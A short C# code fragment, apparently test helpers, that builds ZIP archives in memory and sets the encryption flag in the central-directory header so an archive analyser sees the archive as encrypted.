    private static byte[] Zip(params (string Name, byte[] Content)[] entries)
    {
        using var buffer = new MemoryStream();
        using (var archive = new ZipArchive(buffer, ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var (name, content) in entries)
            {
                using var stream = archive.CreateEntry(name, CompressionLevel.Fastest).Open();
                stream.Write(content);
            }
        }

        return buffer.ToArray();
    }

    /// <summary>Sets the encryption bit in the central directory, which is what an analyser can see without the password.</summary>
    private static byte[] Encrypted(byte[] zip)
    {
        var index = zip.AsSpan().IndexOf("PK\u0001\u0002"u8);
        zip[index + 8] |= 1;
        return zip;
    }
}
